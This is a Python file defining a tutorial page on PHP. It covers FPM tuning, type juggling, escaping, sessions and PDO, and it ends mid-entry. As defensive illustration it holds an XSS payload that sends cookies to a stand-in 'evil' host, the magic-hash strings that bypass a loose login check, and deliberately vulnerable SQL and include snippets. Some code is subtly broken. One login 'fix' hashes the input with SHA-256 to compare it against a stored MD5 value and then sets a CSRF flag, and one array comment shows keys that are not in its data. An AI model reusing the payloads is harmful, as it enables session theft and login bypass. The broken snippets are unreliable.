# -*- coding: utf-8 -*-
"""Deep page: PHP."""

from diagrams import chain, steps

PAGE = {
 "title": "PHP",
 "standfirst": "PHP runs most of the web you have used and gets no respect for it. The language is small, the runtime is a process per request, and almost every production failure is one of five mistakes you can learn in an afternoon.",
 "what": {
  "plain": "PHP is a scripting language built for one job: take an HTTP request, run a script, return bytes. Each request starts with a clean process, loads the code, runs it, and throws the memory away, which is why shared state has to live in a session store or a database. PHP 8 is a different language from the 5.x you may have seen in old tutorials: typed properties, enums, match, named arguments, constructor promotion, real errors for bad types, and a JIT that matters less than opcache.",
  "picture": "A checkout page on four app servers. At 40 requests a second it is fine. At 200, nginx starts returning 502 and the FPM log says the pool is exhausted, because pm.max_children was left at the default of 5 per server and each request waits 300ms on a database query. Raising the pool fixes it for a week, then the database connection count becomes the limit and the same page fails a different way.",
  "aside": "PHP's share nothing design is its best feature and the source of its worst surprises: nothing is cached between requests unless you cache it, and nothing is shared between two requests of the same user unless you put it in a session, a file or Redis.",
 },
 "why": {
  "problem": "A huge amount of paid work is PHP: WordPress sites, Laravel and Symfony products, Magento stores, internal tools written in 2014 that still take orders. Being able to read that code, deploy it safely and fix the 502 at 2am is a marketable skill in every city, and the language is small enough to learn properly in a few weeks.",
  "before": "PHP started as a templating tool for personal homepages and grew into the language behind Facebook, Wikipedia and most of the small web. Its early design choices, magic quotes, register_globals, loose comparison, are exactly the things later versions removed, which is why a tutorial from 2012 teaches habits that are now vulnerabilities.",
  "aside": "The trade: you get the cheapest deploy in the industry, upload files and you are live, and you take on a runtime where every request starts cold and where the language will happily compare a string to a number if you let it.",
 },
 "concepts": [
  {"name": "How a request becomes code: nginx, PHP-FPM, and the lifecycle",
   "body": "nginx does not run PHP. It serves static files and forwards anything ending in .php over FastCGI to PHP-FPM, a process manager that keeps a pool of worker processes alive. One worker takes one request at a time: it starts the script from scratch, runs it, sends the response back, and becomes free. Nothing survives between requests except what you wrote to opcache, a session, or an external store. opcache matters more than the JIT: it stores compiled bytecode in shared memory so a worker does not reparse the same files on every request, which is most of the difference between 40ms and 8ms for a small app. The two numbers that decide capacity are pm.max_children, how many requests can run at once per server, and the memory each worker uses, which is roughly 30 to 60MB for a framework app. Too few children and requests queue until nginx gives up with a 502. Too many and the box starts swapping and every request gets slower. request_terminate_timeout is the safety net that kills a worker stuck on something that will never finish.",
   "code": r"""# /etc/php/8.3/fpm/pool.d/www.conf
pm = dynamic
pm.max_children = 40          ; 40 x 50MB = 2GB of a 4GB box
pm.start_servers = 10
pm.min_spare_servers = 5
pm.max_spare_servers = 15
request_terminate_timeout = 30s
slowlog = /var/log/php-fpm/slow.log
request_slowlog_timeout = 3s

# nginx hands the request over, it does not execute it
location ~ \.php$ {
    include snippets/fastcgi-php.conf;
    fastcgi_pass unix:/run/php/php8.3-fpm.sock;
    fastcgi_read_timeout 35s;
}

# the errors that name the problem
# nginx: connect() to unix:/run/php/php8.3-fpm.sock failed
#        (11: Resource temporarily unavailable)   -> pool exhausted
# nginx: upstream timed out (110)                 -> script slower than the timeout

# check the config before you reload it
php-fpm8.3 -t && systemctl reload php8.3-fpm""",
   "lang": "bash"},
  {"name": "Types, comparison, and the === rule",
   "body": "PHP is dynamically typed and, by default, coerces. declare(strict_types=1) at the top of a file makes function arguments and return values strict, which is worth doing in every file you write, but it does not change comparison operators. == converts both sides to a common type and then compares, and the rules have produced so many bugs that PHP 8 changed them: comparing an int to a non numeric string now compares them as strings, so 0 == 'a' is false where PHP 7 said true. Two rules still bite. Numeric strings compare numerically, so '1e3' == '1000' is true, and two strings that both look like scientific notation compare as numbers, which is why the password hash '0e12345' equals '0e67890' in a loose check. And a function that returns 0 for success is falsy, so if (strpos($haystack, $needle)) is wrong for a match at position zero. Use === and !== for every comparison you care about, in_array with the strict flag, array_search with true, match instead of switch because match compares with ===, and password_verify rather than any comparison of hashes you wrote yourself.",
   "code": r"""var_dump("1" == 1);        // true
var_dump("1" === 1);       // false
var_dump(0 == "a");        // false in PHP 8, true in PHP 7
var_dump("0e123" == "0e456"); // true: both are 0 in scientific notation
var_dump(null == false);   // true

// the classic: a match at position 0 is falsy
if (strpos("hello world", "hello")) { echo "found"; }   // never prints
if (strpos("hello world", "hello") !== false) { echo "found"; }

// strict search, and the flag people forget
in_array("1", [1, 2, 3]);          // true, juggled
in_array("1", [1, 2, 3], true);    // false, what you meant

// match uses === and has no fallthrough
$label = match (true) {
    $total >= 1000 => "large",
    $total > 0     => "small",
    default        => "empty",
};

// a login check that cannot be juggled
if (password_verify($input, $row["password_hash"])) { /* ok */ }""",
   "lang": "php"},
  {"name": "Arrays, which are ordered hash maps",
   "body": "There is no separate list type. A PHP array is an ordered hash map: every value has a key, integer keys can be sparse, and insertion order is preserved, which is why foreach is always in the order you added things. That one fact explains most of the surprises. Numeric strings used as keys become integers, so $a['1'] and $a[1] are the same slot, while '01' stays a string. unset() leaves a hole, so the array is no longer a list and json_encode turns it into an object; array_values() reindexes it. Arrays are values, not references: assigning one copies it, but PHP copies lazily, so passing a large array to a function costs nothing until someone modifies it, and then the whole thing is duplicated. Passing by reference with & writes to the caller's array, which is why a function that sorts in place can change your data. The functions you need are few and worth memorising: array_map, array_filter with its key preserving behaviour, array_reduce, usort with a spaceship comparator, array_key_exists versus isset for null values, and array_column for turning rows into a lookup.",
   "code": r"""$user = ["id" => 7, "email" => "a@b.com"];   // associative
$ids  = [3, 1, 2];                          // also a map: keys 0, 1, 2

unset($ids[1]);
print_r($ids);                  // [0 => 3, 2 => 2], not a list any more
echo json_encode($ids);         // {"0":3,"2":2}, an object, not an array
echo json_encode(array_values($ids));  // [3,2]

$rows = [["id" => 1, "n" => "a"], ["id" => 2, "n" => "b"]];
$byId = array_column($rows, null, "id");    // [1 => ["id" => 1, "total" => 4200], 2 => ["id" => 2, "total" => 800]]

usort($rows, fn($a, $b) => $a["n"] <=> $b["n"]);   // spaceship, stable in 8.0+

// isset is false for a null value, array_key_exists is not
$data = ["deleted_at" => null];
var_dump(isset($data["deleted_at"]));            // false
var_dump(array_key_exists("deleted_at", $data)); // true

// copy on write: this does not duplicate until the second line writes
$copy = $rows;
$copy[0]["n"] = "changed";    // now there are two arrays in memory""",
   "lang": "php"},
  {"name": "Output escaping, and the XSS you ship without noticing",
   "body": "Every byte you echo into HTML is code until you escape it. A name field containing a script tag becomes a script tag, and the browser cannot tell your markup from the attacker's. The rule is one sentence: escape at the point of output, for the context you are outputting into. In HTML that is htmlspecialchars with ENT_QUOTES and ENT_SUBSTITUTE and an explicit UTF-8, wrapped in a two line function so nobody has to remember the flags. In an attribute it is the same function plus quoted attributes. Inside a script block it is json_encode with JSON_HEX_TAG and JSON_HEX_AMP, not htmlspecialchars. In a URL it is rawurlencode. Escaping on input is the mistake that keeps coming back: it corrupts the stored data, it breaks when the same value is rendered into JSON, and it does nothing for a value that arrives from the database written by another system. Store the raw value, escape on the way out. Frameworks do this for you in their template engines, and the bug appears exactly where someone echoes directly, which is why the rule is worth knowing even when the framework hides it.",
   "code": r"""function e(?string $s): string {
    return htmlspecialchars($s ?? "", ENT_QUOTES | ENT_SUBSTITUTE, "UTF-8");
}

// wrong: the name is markup now
echo "<p>Hello " . $user["name"] . "</p>";
// name = <img src=x onerror=fetch('//evil/'+document.cookie)>

// right: the name is text
echo "<p>Hello " . e($user["name"]) . "</p>";

// right, in an attribute
echo '<a href="/u?id=' . (int) $user["id"] . '" title="' . e($user["name"]) . '">';

// right, inside a script block: json, not htmlspecialchars
echo '<script>const user = ' .
     json_encode($user, JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) .
     ';</script>';

// right, in a URL parameter
echo "/search?q=" . rawurlencode($query);

// the header that makes a mistake less fatal
header("Content-Security-Policy: default-src 'self'");""",
   "lang": "php"},
  {"name": "Namespaces, Composer, and the autoloader",
   "body": "A namespace is a prefix that keeps two classes with the same short name apart, and Composer is the tool that maps namespaces to files so PHP can find a class the first time it is used. The mapping is PSR-4: a namespace prefix points at a directory, and the rest of the class name becomes the path, so App\\Orders\\Order lives in src/Orders/Order.php. The autoloader is a closure registered once by vendor/autoload.php, and it runs on every class that is not already loaded, which is why a class that is not in the map fails at the moment it is used with Class not found, not when the file is read. composer.json declares what you need, composer.lock pins the exact versions you got, and the lock file belongs in git so every machine installs the same tree. In production you run composer install --no-dev --optimize-autoloader, never composer update, and if you add classes without regenerating the optimised map you get a class not found error that disappears after composer dump-autoload.",
   "code": r"""{
  "name": "acme/shop",
  "require": { "php": ">=8.3", "guzzlehttp/guzzle": "^7.9" },
  "require-dev": { "phpunit/phpunit": "^11.0" },
  "autoload": { "psr-4": { "App\\": "src/" } },
  "config": { "sort-packages": true }
}

// src/Orders/Order.php
namespace App\Orders;

final class Order { public function __construct(public readonly int $id) {} }

// public/index.php
require __DIR__ . "/../vendor/autoload.php";
use App\Orders\Order;
$order = new Order(7);

# deploy, in this order
composer install --no-dev --optimize-autoloader --no-interaction
php -d opcache.enable_cli=0 bin/console cache:clear   # if the framework has one

# and the error that means the map is stale
# PHP Fatal error: Uncaught Error: Class "App\Orders\Order" not found""",
   "lang": "bash"},
  {"name": "Errors, exceptions, and what kills a request",
   "body": "PHP has two ladders. Errors are the engine complaining: TypeError for a wrong argument type, ValueError for a bad value, and older notices and warnings for undefined variables and array keys. Exceptions are thrown by code. Since PHP 7 both implement Throwable, so a single catch (Throwable $e) sees everything that can be caught, and an uncaught one becomes a fatal error with a stack trace. Fatal errors cannot be caught at all: running out of memory, exceeding max_execution_time, calling an undefined function. The only hook that sees them is register_shutdown_function plus error_get_last, which is how frameworks turn a fatal into a 500 page and a log line. In development display_errors on and error_reporting E_ALL shows everything. In production display_errors off, log_errors on, and one exception handler that logs with a request id and renders a generic page. Never catch Throwable and continue silently: that turns a crash into a wrong answer, which is worse.",
   "code": r"""// one place that decides what a failure looks like
set_exception_handler(function (Throwable $e): void {
    error_log(sprintf("[%s] %s: %s in %s:%d", request_id(), get_class($e),
        $e->getMessage(), $e->getFile(), $e->getLine()));
    http_response_code(500);
    if (ini_get("display_errors")) { echo $e; } else { echo "Something went wrong."; }
});

// fatals only reach a shutdown function
register_shutdown_function(function (): void {
    $err = error_get_last();
    if ($err && in_array($err["type"], [E_ERROR, E_PARSE, E_CORE_ERROR], true)) {
        error_log("fatal: {$err['message']} in {$err['file']}:{$err['line']}");
    }
});

// the errors you will actually see
// PHP Warning:  Undefined array key "coupon" in /app/cart.php on line 41
// PHP Fatal error:  Uncaught TypeError: total(): Argument #1 ($items)
//   must be of type array, string given
// PHP Fatal error:  Allowed memory size of 134217728 bytes exhausted
//   (tried to allocate 20480 bytes)

// and a typed signature that turns a silent bug into a TypeError
function total(array $items): int { return array_sum($items); }""",
   "lang": "php"},
  {"name": "Sessions, cookies, and the file that serialises your users",
   "body": "A session is a random id in a cookie plus a blob of data on the server, and PHP's default storage is one file per session in /var/www/sessions or /tmp. session_start reads the cookie, opens the file, and takes an exclusive lock on it, which it holds until the script ends. That lock is the part nobody tells you about: two requests from the same browser, a page load and an AJAX call, run one after the other even though they are on different workers, because the second one blocks on the file. A slow endpoint that starts a session therefore freezes the whole tab. The fix is session_write_close as soon as you have read or written what you need, or a session handler backed by Redis, which still locks unless you configure it not to. The security settings are three flags and one call: httponly so JavaScript cannot read the cookie, secure so it never travels over plain HTTP, samesite=Lax so another site cannot post with it, and session_regenerate_id(true) on login so a session id fixed before login cannot be reused after it. Store the session id in a cookie only, never in a URL, and set a lifetime on the server side, not just on the cookie.",
   "code": r"""// php.ini
session.cookie_httponly = 1
session.cookie_secure = 1
session.cookie_samesite = "Lax"
session.use_strict_mode = 1        ; reject ids the server did not issue
session.gc_maxlifetime = 3600
session.save_path = "/var/lib/php/sessions"

// login: new id, then the data
session_start();
session_regenerate_id(true);       // old id deleted, not just abandoned
$_SESSION["user_id"] = $user["id"];

// a slow endpoint: stop holding the lock before the slow part
session_start();
$userId = $_SESSION["user_id"] ?? null;
session_write_close();             // everything after this runs unblocked
$report = $db->runSlowReport($userId);

// the warning that means output happened before the cookie
// PHP Warning:  session_start(): Cannot start session when headers already sent
// and the one that means the id is not yours
// PHP Warning:  session_start(): Session ID is too long or contains illegal characters""",
   "lang": "php"},
  {"name": "PDO, prepared statements, and the transaction you forgot",
   "body": "PDO is the database layer you should use: one API for MySQL, Postgres and SQLite, prepared statements, and exceptions instead of silent false returns. Three settings at construction decide whether it behaves like a modern library. Set ATTR_ERRMODE to ERRMODE_EXCEPTION so a failed query throws instead of returning false, set ATTR_DEFAULT_FETCH_MODE to FETCH_ASSOC so rows are arrays you can read, and set ATTR_EMULATE_PREPARES to false on MySQL so the statement is prepared on the server, which gives you real parameter typing and the server's own plan cache. A prepared statement is how you pass data: the SQL is fixed and the values travel separately, so a quote in a name can never become syntax. What it does not do is make a multi step operation atomic. If you insert an order and then insert its lines and the second insert fails, you have an order with no lines unless both statements are inside beginTransaction and commit, with a rollback in the catch. One connection per request is normal in PHP because the process is the request: there is no pool to manage, which is also why a long transaction blocks other users of the same rows and why the connection count is your real database concurrency.",
   "code": r"""$pdo = new PDO("mysql:host=db;dbname=shop;charset=utf8mb4", $user, $pass, [
    PDO::ATTR_ERRMODE            => PDO::ERRMODE_EXCEPTION,
    PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
    PDO::ATTR_EMULATE_PREPARES   => false,   // real server side prepares
]);

// data goes in parameters, never in the string
$stmt = $pdo->prepare("SELECT id, total FROM orders WHERE customer_id = ? AND status = ?");
$stmt->execute([$customerId, "paid"]);
$orders = $stmt->fetchAll();

// two statements that must both happen
$pdo->beginTransaction();
try {
    $ins = $pdo->prepare("INSERT INTO orders (customer_id, total) VALUES (?, ?)");
    $ins->execute([$customerId, $total]);
    $orderId = (int) $pdo->lastInsertId();

    $line = $pdo->prepare("INSERT INTO order_lines (order_id, sku, qty) VALUES (?, ?, ?)");
    foreach ($items as $item) { $line->execute([$orderId, $item["sku"], $item["qty"]]); }

    $pdo->commit();
} catch (Throwable $e) {
    $pdo->rollBack();        // no half written order
    throw $e;
}

// the exception that means your SQL is wrong, not your data
// PDOException: SQLSTATE[42S02]: Base table or view not found: 1146""",
   "lang": "php"},
 ],
 "worked": [
  {"title": "The 502s that start every day at noon",
   "problem": "An nginx plus PHP-FPM app returns 502 for about four minutes every day at noon, when a report page is popular. CPU is at 20 percent, the database is idle, and the error log has one line repeated thousands of times.",
   "steps": [
    {"text": "Read the actual error before changing a setting. The nginx line names the failure precisely.",
     "code": r"""tail -200 /var/log/nginx/error.log
# connect() to unix:/run/php/php8.3-fpm.sock failed
#   (11: Resource temporarily unavailable) while connecting to upstream
# that is the socket backlog: every FPM worker is busy""",
     "lang": "bash"},
    {"text": "Confirm it is concurrency and not a crash: the pool status page shows busy versus idle workers.",
     "code": r"""# /etc/php/8.3/fpm/pool.d/www.conf
pm.status_path = /fpm-status
# then: curl -s localhost/fpm-status?full
# pool: www  process manager: dynamic
# active processes: 5   idle processes: 0   max children reached: 1,482""",
     "lang": "bash"},
    {"text": "Find out why each request takes long enough to hold a worker: the slow log answers that in one line per request.",
     "code": r"""# request_slowlog_timeout = 3s
tail -5 /var/log/php-fpm/slow.log
# [28-Dec-2026 12:00:04] [pool www] pid 4821
# script_filename = /srv/app/public/report.php
# [0x00007f] PDOStatement->execute() /srv/app/src/Report.php:88""",
     "lang": "bash"},
    {"text": "Fix the cause first: the report queries a table without an index, so each request takes 2.5s. Then size the pool to the box.",
     "code": r"""EXPLAIN SELECT sum(total) FROM orders WHERE created_at >= ? AND status = 'paid';
-- type: ALL, rows: 1,204,882  -> add the index
CREATE INDEX orders_created_status_idx ON orders (created_at, status);

# and size honestly: 4GB box, 50MB per worker, leave 1GB for the OS
# pm.max_children = (4096 - 1024) / 50 = 61, use 50
pm = dynamic
pm.max_children = 50""",
     "lang": "bash"},
    {"text": "Verify with the two numbers that failed: max children reached, and 502s per minute.",
     "code": r"""curl -s localhost/fpm-status | grep "max children reached"   # 0
awk '{print $9}' /var/log/nginx/access.log | grep -c 502      # 0
# p95 for /report.php: 2.5s -> 180ms""",
     "lang": "bash"}],
   "final": "A pool exhaustion read as a queue, the slow query behind it indexed, and the pool sized from memory rather than copied from a tutorial."},
  {"title": "The login that accepted the wrong password",
   "problem": "A legacy login compares the submitted password to a hash in the database with ==, because the hash was stored instead of a password_hash. A security review says the login can be bypassed. Nobody believes it until someone does it.",
   "steps": [
    {"text": "Reproduce the class of bug in three lines, so the fix is obviously necessary.",
     "code": r"""var_dump("0e123456789" == "0e987654321");   // true
// both strings look like 0 x 10^n, so PHP compares them as numbers: 0 == 0""",
     "lang": "php"},
    {"text": "Show why it applies here: an MD5 hash that starts with 0e and has digits after it is numerically zero.",
     "code": r"""$stored = "0e462097431906509019562988736854";  // md5 of "240610708"
$supplied = "0e830400451993494058024219903391"; // md5 of "QNKCDZO"
var_dump($stored == $supplied);   // true, and the password was never checked""",
     "lang": "php"},
    {"text": "Replace the comparison, then replace the storage. A hash you can compare with == is not a password hash.",
     "code": r"""// immediate: constant time comparison, no juggling
if ($stored !== "" && hash_equals($stored, hash("sha256", $supplied))) {
    $_SESSION["csrf_ok"] = true;
}

// correct: a real password hash, verified by the function that made it
$hash = password_hash($plain, PASSWORD_DEFAULT);      // 60 chars, bcrypt or argon2
if (password_verify($plain, $row["password_hash"])) { /* ok */ }
if (password_needs_rehash($row["password_hash"], PASSWORD_DEFAULT)) { /* upgrade */ }""",
     "lang": "php"},
    {"text": "Add the second half of a login: a new session id, and a rate limit so guessing is not free.",
     "code": r"""session_regenerate_id(true);
$_SESSION["user_id"] = $row["id"];
$_SESSION["login_at"] = time();

// 5 attempts per email per 15 minutes, in Redis
$key = "login:" . strtolower($email);
if ((int) $redis->incr($key) === 1) { $redis->expire($key, 900); }
if ((int) $redis->get($key) > 5) { http_response_code(429); exit; }""",
     "lang": "php"},
    {"text": "Write the test that would have caught it, with the magic strings as data.",
     "code": r"""public function testMagicHashDoesNotAuthenticate(): void {
    $this->assertFalse($this->auth->attempt("QNKCDZO", "240610708"));
}""",
     "lang": "php"}],
   "final": "A type juggling bug demonstrated with real hashes, the comparison fixed, the storage upgraded, and a test that keeps both honest."},
  {"title": "The page that waits eight seconds for another page",
   "problem": "A dashboard loads in 300ms on its own. When it polls an endpoint every ten seconds, clicks stop working for eight seconds at a time. The endpoint is slow but it runs on a different worker, and there are 40 workers free.",
   "steps": [
    {"text": "Reproduce with two requests from the same cookie jar, and time them.",
     "code": r"""time curl -s -b cookies.txt localhost/slow.php &     # 8s
time curl -s -b cookies.txt localhost/fast.php      # 8s, blocked
time curl -s localhost/fast.php                     # 0.02s, no cookie""",
     "lang": "bash"},
    {"text": "Name the lock. The session file is held exclusively for the life of the request that started it.",
     "code": r"""lsof /var/lib/php/sessions/sess_abc123
# php-fpm8.3  4821  www-data  3uW  REG  254,1  120  0 /var/lib/php/sessions/sess_abc123
# the W is a write lock, and the second worker is waiting on it""",
     "lang": "bash"},
    {"text": "Close the session as soon as the data is read, before the slow work.",
     "code": r"""session_start();
$userId = $_SESSION["user_id"] ?? null;
session_write_close();          // lock released here
$rows = $db->runSlowQuery($userId);   // other requests are free now
echo json_encode($rows);""",
     "lang": "php"},
    {"text": "For a real app, move sessions to Redis and stop writing to them on read-only requests.",
     "code": r"""session.save_handler = redis
session.save_path = "tcp://redis:6379?database=1"
# redis still locks per session unless you set session.lazy_write=1
# and avoid writing on GET requests, which is the real fix""",
     "lang": "bash"},
    {"text": "Prove it with the same two curl calls, run again.",
     "code": r"""time curl -s -b cookies.txt localhost/slow.php &   # 8s
time curl -s -b cookies.txt localhost/fast.php    # 0.03s""",
     "lang": "bash"}],
   "final": "A lock found by timing two requests, released at the right line, and a session store that stops serialising a user's tabs."},
  {"title": "The upload that took the whole server down",
   "problem": "A product image upload endpoint uses file_get_contents on the uploaded file to check it is an image. A customer uploads 40 photos at once, PHP hits its memory limit, and the box starts swapping until every request times out.",
   "steps": [
    {"text": "Read the limits, all four of them, because they interact and the smallest one wins.",
     "code": r"""php -i | grep -E "memory_limit|upload_max_filesize|post_max_size|max_file_uploads"
# memory_limit => 128M
# upload_max_filesize => 2M
# post_max_size => 8M
# max_file_uploads => 20""",
     "lang": "bash"},
    {"text": "Find the line that buffers the file, which multiplies memory by the upload size.",
     "code": r"""$bytes = file_get_contents($_FILES["photo"]["tmp_name"]);  // 40MB in memory
$img = imagecreatefromstring($bytes);                       // 3x that again as RGB""",
     "lang": "php"},
    {"text": "Validate without reading the whole file: size, then the MIME type the server detected, then dimensions from the header.",
     "code": r"""$f = $_FILES["photo"] ?? null;
if (!$f || $f["error"] !== UPLOAD_ERR_OK) { http_response_code(400); exit; }
if ($f["size"] > 8 * 1024 * 1024) { http_response_code(413); exit; }
if (!is_uploaded_file($f["tmp_name"])) { http_response_code(400); exit; }

$info = getimagesize($f["tmp_name"]);      // reads the header only
$allowed = [IMAGETYPE_JPEG => "jpg", IMAGETYPE_PNG => "png", IMAGETYPE_WEBP => "webp"];
if (!$info || !isset($allowed[$info[2]])) { http_response_code(415); exit; }""",
     "lang": "php"},
    {"text": "Store outside the web root with a generated name, and never trust the client's filename or extension.",
     "code": r"""$name = bin2hex(random_bytes(16)) . "." . $allowed[$info[2]];
$dest = "/srv/uploads/" . $name;             // not under public/
move_uploaded_file($f["tmp_name"], $dest);
chmod($dest, 0640);""",
     "lang": "php"},
    {"text": "Raise the limits that need raising, and prove the endpoint with 40 concurrent uploads.",
     "code": r"""# php.ini: accept the body, but never let one request buffer it
upload_max_filesize = 8M
post_max_size = 40M
memory_limit = 256M

# nginx must agree, or it rejects before PHP sees anything
client_max_body_size 40m;

# load test: 40 x 6MB, RSS stays under 300MB, zero 500s""",
     "lang": "bash"}],
   "final": "Limits read before they were hit, validation that never loads the file into memory, and storage that a request cannot turn into a script."},
 ],
 "mistakes": [
  {"title": "Comparing with == where a security decision depends on it",
   "wrong": r"""if ($row["password_hash"] == md5($input)) { login(); }
if ($_GET["token"] == $expected) { confirm(); }""",
   "right": r"""if (password_verify($input, $row["password_hash"])) { login(); }
if (hash_equals($expected, (string) $_GET["token"])) { confirm(); }""",
   "why": "== converts both sides to a common type, so two strings that look like 0e followed by digits compare equal, and a hash that begins that way accepts any password with the same shape. The comparison also leaks timing. You find it in a security review, or when someone logs in with a password nobody set. Use password_verify for passwords, hash_equals for tokens and signatures, and === everywhere else, and add a test with the known magic strings so a regression fails loudly."},
  {"title": "Echoing user data straight into HTML",
   "wrong": r"""echo "<p>" . $_GET["name"] . "</p>";
echo '<input value="' . $row["company"] . '">';""",
   "right": r"""echo "<p>" . e($_GET["name"]) . "</p>";
echo '<input value="' . e($row["company"]) . '">';""",
   "why": "Anything you echo becomes markup, so a name containing a script tag runs in every visitor's browser with their session. The stored version is worse: one comment field infects every page that renders it. You find it with a payload in a form field, or in a report from someone who did. Escape at output with htmlspecialchars and explicit flags, keep a single e() helper so the flags are never forgotten, and send a Content-Security-Policy so a missed escape is not automatically fatal."},
  {"title": "Building SQL with concatenation",
   "wrong": r"""$sql = "SELECT * FROM users WHERE email = '" . $_POST["email"] . "'";
$rows = $pdo->query($sql)->fetchAll();""",
   "right": r"""$stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");
$stmt->execute([$_POST["email"]]);
$rows = $stmt->fetchAll();""",
   "why": "Concatenation makes the input part of the statement, so a quote ends the string and the rest becomes SQL. It also breaks on the first customer with an apostrophe in their name, which is usually how it is noticed. You find it in a scan, or in a support ticket about a name that cannot log in. Prepare the statement with placeholders for every value, build an IN list from a generated list of question marks, and allowlist column names for ORDER BY, because identifiers cannot be parameterised."},
  {"title": "Leaving display_errors on in production",
   "wrong": r"""; php.ini on the production box
display_errors = On
error_reporting = E_ALL""",
   "right": r"""; production
display_errors = Off
log_errors = On
error_log = /var/log/php/error.log
error_reporting = E_ALL""",
   "why": "A warning on a production page prints the file path, the line and sometimes a query, which is a map for an attacker, and it corrupts the response for a user, including inside a JSON body. You find it when an API client chokes on a warning printed before the JSON, or when a scan reports full path disclosure. Log everything with E_ALL, display nothing, and give the user one generic error page with a request id that matches the log line."},
  {"title": "Including a file chosen by the user",
   "wrong": r"""$page = $_GET["page"] ?? "home";
include __DIR__ . "/pages/" . $page . ".php";""",
   "right": r"""$allowed = ["home" => "home.php", "pricing" => "pricing.php"];
$file = $allowed[$_GET["page"] ?? "home"] ?? $allowed["home"];
include __DIR__ . "/pages/" . $file;""",
   "why": "A path from the request can contain ../, an absolute path, or a stream wrapper, so the include reads a file you never meant to expose, and if the file contains PHP it runs. You find it in a scanner report or when a page renders the contents of /etc/passwd. Map request values to a fixed allowlist of files, never pass a request value to include, require, or any file function, and keep uploads out of any directory that PHP can execute."},
 ],
 "interview": [
  {"q": "Walk me through what happens between a request for index.php and the response.",
   "a": "nginx serves static files itself and forwards .php over FastCGI to PHP-FPM, which hands the request to a free worker process. The worker starts the script from scratch, the autoloader loads classes, opcache supplies compiled bytecode from shared memory, the script runs and writes the response, and the worker returns to the pool with nothing kept in memory. That share nothing design is why state lives in sessions, Redis or the database."},
  {"q": "What is the difference between == and ===, and why does it matter for security?",
   "a": "== converts both operands to a common type and compares the results, so '1' equals 1 and two strings that both look like scientific notation compare equal as numbers. === compares type and value, so it never juggles. It matters because a loose comparison on a password hash or a token can accept a value that was never issued, and because the fix is a specific function: password_verify for passwords and hash_equals for tokens."},
  {"q": "Why is if (strpos($haystack, $needle)) wrong?",
   "a": "strpos returns the position of the match, and a match at position zero returns 0, which is falsy, so the condition is false exactly when the match is at the start of the string. The correct check compares to false with a strict operator: strpos($haystack, $needle) !== false. The same class of bug appears with array_search returning 0 and with any function that uses false for failure and 0 for a valid result."},
  {"q": "Are PHP arrays lists or maps?",
   "a": "Both: an array is an ordered hash map where integer keys can be sparse and insertion order is preserved. That means unset leaves holes, json_encode turns a holed array into an object, and array_values is needed to get a list back. It also means lookup by key is constant time, while in_array is a linear scan unless you flip the array with array_flip."},
  {"q": "What does opcache do, and how does that change your deploy?",
   "a": "It stores compiled bytecode in shared memory so each request does not parse the same files again, which is most of the speed difference for a small app. If opcache.validate_timestamps is off in production, which is the right setting, new code is not picked up until the cache is cleared, so a deploy must reload PHP-FPM or call opcache_reset. Without that step the deploy appears to do nothing and everyone blames the cache layer."},
  {"q": "How do you size pm.max_children?",
   "a": "From memory, not from a blog post: available RAM minus what the OS and other services need, divided by the resident memory of one worker, which is roughly 30 to 60MB for a framework app. Then check it against the database's connection limit, because every worker can hold a connection. If the number is small, the fix is making requests faster, not adding workers."},
  {"q": "How do sessions work, and why can two requests from one user block each other?",
   "a": "The session id lives in a cookie and the data lives in a file or Redis, keyed by that id. PHP's file handler takes an exclusive lock on the file for the life of the request, so a second request from the same browser waits until the first finishes. That is why a slow AJAX endpoint freezes the page. The fixes are session_write_close before the slow work, or a session store that does not hold a lock for the whole request."},
  {"q": "How do prepared statements prevent SQL injection, and what does emulated prepares change?",
   "a": "The SQL text is sent with placeholders and the values are sent separately, so the database parses the statement once and never treats a value as syntax. With emulated prepares, PDO builds the final string on the client by quoting and substituting, which reintroduces edge cases in charset handling and gives you string typed parameters. Setting ATTR_EMULATE_PREPARES to false uses real server side prepares and returns native types."},
  {"q": "Where do you escape output, and why not on input?",
   "a": "At output, for the context it lands in: htmlspecialchars for HTML text and attributes, json_encode with the hex flags inside a script block, rawurlencode in URLs. Escaping on input corrupts the stored value, breaks every other consumer of that data, and does nothing for data written by another system. Store what the user gave, escape where it is rendered."},
  {"q": "How would you import a 500MB CSV without hitting memory or time limits?",
   "a": "Stream it: fopen and fgetcsv read one row at a time, so memory stays flat regardless of file size. Insert in batches inside a transaction, record progress so a failure can resume, and run the import in a CLI script or a queue worker rather than in a web request, because a web request has max_execution_time and a user waiting. Report progress from a table the browser polls."},
 ],
 "practice": [
  {"task": "Build a login form with password_hash, a regenerated session id, a CSRF token and a rate limit, then try to break each of the four.",
   "good": "Each defence demonstrated by an attack that now fails: a replayed session id, a posted form without the token, a sixth attempt inside the window. A good answer shows the code that rejects each one and the log line that records it."},
  {"task": "Take an upload endpoint and make it safe: size limit, detected MIME type, a random filename, storage outside the web root, and no full file read into memory.",
   "good": "A 40MB file rejected with 413, a PHP file renamed to .jpg rejected by getimagesize, an uploaded .php that cannot be executed, and resident memory flat under concurrent uploads. A good answer names the four limits that interact: upload_max_filesize, post_max_size, memory_limit and client_max_body_size."},
  {"task": "Write a CLI import script that reads a large CSV with fgetcsv, inserts in batches of 500, and can resume after being killed.",
   "good": "Memory flat at a few megabytes, a recorded line number, and identical row counts after a kill and restart. A good answer puts the work in a CLI script rather than a web request, and says why max_execution_time makes the web version the wrong shape."},
 ],
 "next": [
  ("PHP manual, the language reference", "https://www.php.net/manual/en/langref.php"),
  ("PHP manual, PDO and prepared statements", "https://www.php.net/manual/en/pdo.prepared-statements.php"),
  ("PHP: The Right Way", "https://phptherightway.com/"),
  ("PHP-FPM configuration reference", "https://www.php.net/manual/en/install.fpm.configuration.php"),
 ],
}

COMPANY = [{
 "title": "A PHP app on four servers",
 "context": "A store runs on PHP 8.3 with nginx and PHP-FPM on four app servers behind a load balancer, MySQL for data, Redis for sessions and the queue, and a deploy that is a git checkout plus composer install. There is no long lived process and no in memory cache of its own, so every problem shows up either as a request that takes too long, a pool with no free workers, or code that is not the code you think is running.",
 "flow": [
  {"step": "Deploy: build the dependencies once, then release by directory",
   "code": r"""cd /srv/releases/20261228-1200
git clone --depth 1 -b main git@github.com:acme/shop.git .
composer install --no-dev --optimize-autoloader --no-interaction
ln -sfn /srv/releases/20261228-1200 /srv/app/current   # atomic switch

# never composer update on a server: the lock file is the build"""},
  {"step": "Reload: new code only exists after the opcache is cleared",
